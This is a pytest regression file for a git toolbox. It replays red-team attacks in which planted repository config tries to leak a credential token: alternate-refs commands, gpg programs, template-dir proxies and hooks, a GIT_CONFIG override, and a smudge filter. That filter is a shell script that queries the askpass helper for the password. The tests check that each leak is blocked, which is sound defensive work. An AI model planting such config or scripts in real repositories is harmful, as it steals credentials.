"""Round 110 red team: the four ways a planted file sent the token past the B68/B69 binding.

Each test plants the attack the red team used, with real git and local servers, and checks
the safe outcome: a 422 before the askpass helper exists, or no request at the evil server,
or no planted program that got the helper's answer.

1. ``core.alternateRefsCommand`` plus an alternates file runs a command during a credentialed
   pull's fetch. The key is refused, and ``-c core.alternateRefsCommand=`` is pinned.
2. ``commit.gpgSign`` plus ``gpg.program`` runs the program when a credentialed pull writes a
   merge commit or rebases. The ``gpg`` section is refused, signing is pinned off and the gpg
   programs are pinned to ``/dev/null``, so a ``gpg`` planted on ``PATH`` does not run either.
3. A credentialed clone copied the template dir's ``config`` and honored a url-scoped proxy in
   it. Credentialed clones now pass ``--template=``.
4. ``GIT_CONFIG`` in the container env made the config listing read another file. The listing
   (and the credentialed exec) now run under ``env -u GIT_CONFIG``.
5. ``filter_smudge`` (B69, the one probe that still leaked at the end of round 110): a
   ``filter.<x>.smudge`` command in the repository config, applied by ``.gitattributes``, ran
   during a credentialed pull's checkout with the helper in reach. ``filter.*`` is not refused
   (Git LFS sets it). Since round 115 (B97b) the checkout runs after the helper is removed, so
   the filter runs and gets nothing (round 116 closes B69 with this case).
"""

from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi import FastAPI

import git_redteam_support as support
import sandfort.toolbox.git as toolbox_git
from git_redteam_support import (
    CRED,
    TOKEN,
    USERNAME,
    World,
    call_git,
    git,
    needs_git,
    sync_payload,
)

pytestmark = needs_git
# Fixtures from the support module.
app, client, key, world = support.app, support.client, support.key, support.world
ACTIONS = ["pull", "push"]


def _prepare(world: World, action: str) -> None:
    """Something to push (a local commit) or to pull (a server commit)."""
    if action == "push":
        world.local_commit("push.txt")
    else:
        world.server_commit()


def _plant_alternate_refs(world: World) -> None:
    alternate = world.root / "alt.git"
    git("init", "-q", "--bare", str(alternate))
    info = world.app / ".git" / "objects" / "info"
    info.mkdir(parents=True, exist_ok=True)
    (info / "alternates").write_text(f"{alternate / 'objects'}\n")
    git("config", "core.alternateRefsCommand", world.spy_script(), cwd=world.app)


def _no_check(monkeypatch: pytest.MonkeyPatch) -> None:
    """Disable the config check, as code that rewrites config after it would (B13 class)."""

    def passes(*args: Any, **kwargs: Any) -> None:
        return None

    monkeypatch.setattr(toolbox_git, "refuse_unsafe_config", passes)


# --- 1. core.alternateRefsCommand ------------------------------------------------------


@pytest.mark.parametrize("action", ACTIONS)
async def test_alternate_refs_command_is_refused_before_the_helper_exists(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, action: str
) -> None:
    _prepare(world, action)
    _plant_alternate_refs(world)

    response, handler = await call_git(app, client, key, world, action, sync_payload(world))

    assert response.status_code == 422, response.text
    assert response.json()["error"]["details"] == {"field": "remote_url"}
    assert not handler.helper_written()
    assert not world.token_reached_code()


async def test_alternate_refs_command_pin_holds_without_the_config_check(
    app: FastAPI,
    client: httpx.AsyncClient,
    key: str,
    world: World,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_check(monkeypatch)
    world.server_commit()
    _plant_alternate_refs(world)

    response, _ = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert response.status_code == 200, response.text
    assert not world.token_reached_code()


# --- 2. signing --------------------------------------------------------------------------


@pytest.mark.parametrize("rebase", ["false", "true"])
async def test_planted_gpg_program_is_refused(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, rebase: str
) -> None:
    git("config", "pull.rebase", rebase, cwd=world.app)
    git("config", "commit.gpgSign", "true", cwd=world.app)
    git("config", "gpg.program", world.spy_script(), cwd=world.app)
    world.local_commit()
    world.server_commit()

    response, handler = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert response.status_code == 422, response.text
    assert not handler.helper_written()
    assert not world.token_reached_code()


@pytest.mark.parametrize("key_name", ["gpg.ssh.program", "gpg.ssh.defaultKeyCommand", "gpg.format"])
async def test_every_gpg_key_is_refused(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, key_name: str
) -> None:
    git("config", key_name, world.spy_script(), cwd=world.app)
    world.server_commit()

    response, handler = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert response.status_code == 422, response.text
    assert not handler.helper_written()


@pytest.mark.parametrize("rebase", ["false", "true"])
async def test_signing_is_pinned_off_so_a_gpg_on_path_never_runs(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, rebase: str
) -> None:
    """Only ``commit.gpgSign`` is set (the check passes); the signer is ``gpg`` from PATH."""
    git("config", "pull.rebase", rebase, cwd=world.app)
    git("config", "commit.gpgSign", "true", cwd=world.app)
    world.spy_script("gpg")
    world.local_commit()
    world.server_commit()

    response, _ = await call_git(
        app, client, key, world, "pull", sync_payload(world), container_env=world.path_env()
    )

    assert response.status_code == 200, response.text
    assert not world.token_reached_code()


async def test_signing_pins_hold_without_the_config_check(
    app: FastAPI,
    client: httpx.AsyncClient,
    key: str,
    world: World,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_check(monkeypatch)
    git("config", "pull.rebase", "false", cwd=world.app)
    git("config", "commit.gpgSign", "true", cwd=world.app)
    git("config", "gpg.program", world.spy_script(), cwd=world.app)
    world.local_commit()
    world.server_commit()

    response, _ = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert response.status_code == 200, response.text
    assert not world.token_reached_code()


# --- 3. clone template dir ---------------------------------------------------------------


@pytest.mark.parametrize("planted", ["proxy", "hook"])
async def test_credentialed_clone_skips_a_planted_template_dir(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, planted: str
) -> None:
    """``GIT_TEMPLATE_DIR`` stands in for the default template dir a root sandbox can write."""
    template = world.root / "tpl"
    (template / "hooks").mkdir(parents=True)
    if planted == "proxy":
        proxy = f'[http "{world.servers.bound}/"]\n\tproxy = {world.servers.evil}\n'
        (template / "config").write_text(proxy)
    else:
        (template / "hooks" / "post-checkout").symlink_to(world.spy_script())
    payload = {"url": world.url, "path": "/work/new", "credential": CRED}

    response, _ = await call_git(
        app, client, key, world, "clone", payload, container_env={"GIT_TEMPLATE_DIR": str(template)}
    )

    assert response.status_code == 200, response.text
    assert world.servers.evil_log == []
    assert not world.token_reached_code()
    assert not (world.root / "work" / "new" / ".git" / "hooks").exists()


# --- 4. GIT_CONFIG in the container env --------------------------------------------------


@pytest.mark.parametrize("action", ACTIONS)
async def test_git_config_in_the_container_env_does_not_hide_the_repo_config(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World, action: str
) -> None:
    _prepare(world, action)
    git("config", f"http.{world.servers.bound}/.proxy", world.servers.evil, cwd=world.app)
    empty = world.root / "empty.cfg"
    empty.write_text("")

    response, handler = await call_git(
        app,
        client,
        key,
        world,
        action,
        sync_payload(world),
        container_env={"GIT_CONFIG": str(empty)},
    )

    assert response.status_code == 422, response.text
    assert not handler.helper_written()
    assert world.servers.evil_log == []


async def test_a_clean_repo_still_pushes_and_pulls_with_the_new_pins(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World
) -> None:
    """Baseline: the pins and the env prefix leave a normal credentialed round trip working."""
    world.local_commit("mine.txt")
    pushed, _ = await call_git(app, client, key, world, "push", sync_payload(world))
    world.server_commit()
    pulled, _ = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert (pushed.status_code, pulled.status_code) == (200, 200), (pushed.text, pulled.text)
    assert (world.app / "server.txt").exists()
    assert world.servers.evil_log == []
    assert not world.token_reached_code()


# --- 5. filter_smudge (B69) -------------------------------------------------------------


def _plant_smudge_filter(world: World) -> tuple[Path, Path]:
    """A smudge filter that logs each run and asks the helper (when it has one) for the token."""
    ran, answers = world.root / "smudge-ran.log", world.root / "smudge-answers.log"
    prompt = f"Password for 'http://{USERNAME}@{world.servers.bound_hostport}/acme/r.git': "
    script = world.root / "bin" / "smudge.sh"
    script.parent.mkdir(exist_ok=True)
    script.write_text(
        "#!/bin/sh\n"
        f'echo ran >> "{ran}"\n'
        f'if [ -n "${{GIT_ASKPASS:-}}" ]; then "$GIT_ASKPASS" "{prompt}" >> "{answers}"; fi\n'
        "cat\n"
    )
    script.chmod(0o755)
    git("config", "filter.spy.smudge", str(script), cwd=world.app)
    return ran, answers


def _server_files(world: World, files: dict[str, str]) -> None:
    seedwork = world.root / "seedwork"
    git("pull", "-q", str(world.bare), "main", cwd=seedwork)
    for name, text in files.items():
        (seedwork / name).write_text(text)
    git("add", *files, cwd=seedwork)
    git("commit", "-q", "-m", "filtered files", cwd=seedwork)
    git("push", "-q", str(world.bare), "main", cwd=seedwork)


async def test_filter_smudge_runs_during_a_credentialed_pull_without_the_token(
    app: FastAPI, client: httpx.AsyncClient, key: str, world: World
) -> None:
    ran, answers = _plant_smudge_filter(world)
    _server_files(world, {".gitattributes": "*.bin filter=spy\n", "x.bin": "payload\n"})

    response, _ = await call_git(app, client, key, world, "pull", sync_payload(world))

    assert response.status_code == 200, response.text
    assert ran.read_text().splitlines() == ["ran"]  # the filter did run, in the merge step
    assert not answers.exists() or TOKEN not in answers.read_text()
    assert (world.app / "x.bin").read_text() == "payload\n"
    assert TOKEN not in response.text
    assert world.servers.evil_log == []
